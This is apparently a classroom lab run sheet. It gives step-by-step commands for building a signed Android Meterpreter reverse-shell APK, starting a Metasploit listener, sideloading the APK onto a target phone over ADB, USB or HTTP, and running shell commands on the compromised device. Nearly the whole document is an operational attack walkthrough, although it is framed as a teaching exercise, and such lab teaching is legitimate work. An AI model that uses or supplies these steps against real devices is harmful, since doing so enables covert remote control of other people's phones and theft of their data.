# Lab Procedure — Step-by-Step Demo

Use this as your run sheet for the in-class demo or lab submission.

---

## Before You Start

- Know your **listener IP** (LHOST): e.g. your machine’s IP on the lab network or VPN.
- Use the same **LHOST** and **LPORT** (e.g. `4444`) for both payload and listener.
- Ensure Metasploit and OpenJDK are installed; optionally Android build-tools for signing.

---

## Procedure

### Step 1 — Start the listener

On your attack machine, start the Metasploit handler so it is ready to receive the callback:

```bash
./apk-tool.sh listen LHOST=YOUR_IP LPORT=4444
```

Replace `YOUR_IP` with your actual IP. Leave this terminal open; you will see the session when the payload runs.

---

### Step 2 — Generate the payload

In a **second** terminal, generate the Android payload with the **same** LHOST and LPORT, and sign it in one go:

```bash
./apk-tool.sh generate LHOST=YOUR_IP LPORT=4444 --sign
```

- First-time signing: the script creates a keystore and asks for a passphrase — **save it**.
- Output: `fullperm-signed.apk` in the current directory.

---

### Step 3 — Transfer the APK to the target

Copy `fullperm-signed.apk` to the Android device, for example:

- **ADB:** `adb install fullperm-signed.apk`
- **USB:** copy file to device storage, then open with a file manager and install.
- **HTTP:** serve the file (e.g. `python3 -m http.server 8080`) and download on the device.

On the device, allow **Install from unknown sources** if prompted.

---

### Step 4 — Install and run the app

1. Install the APK (tap the file or use Package Installer).
2. Open the app (no GUI is required for the payload — launching it is enough).
3. In the **listener** terminal you should see a new Meterpreter session.

---

### Step 5 — Interact with the session

**Option A — In the listener terminal (msfconsole):**

- At the `msf6 exploit(multi/handler) >` prompt, press **Enter** or use `sessions -i 1` (or the session ID shown) to interact.
- Type `shell` to get a shell on the device, then run commands (e.g. `id`, `cat /proc/version`).

**Option B — Using run-on-target.py (RPC):**

1. In another terminal, start the RPC daemon:  
   `msfrpcd -P yourpassword -S`
2. Run the command runner:  
   `MSFRPC_PASSWORD=yourpassword ./run-on-target.py`
3. You get a `target>` prompt; type commands (e.g. `id`) and see output. Type `exit` or `quit` to leave.

---

### Step 6 — Run commands and capture output

Run at least one command on the target and save the output for your report, e.g.:

- `id`
- `cat /proc/version`
- `pwd`

Screenshot or copy the output for your lab report.

---

## Checklist for Demo / Submission

- [ ] Listener started with correct LHOST/LPORT.
- [ ] Payload generated and signed (`fullperm-signed.apk`).
- [ ] APK installed and launched on target; session received.
- [ ] At least one command executed on target and output captured.
- [ ] Lab report completed (see [LAB-REPORT-TEMPLATE.md](../LAB-REPORT-TEMPLATE.md)).
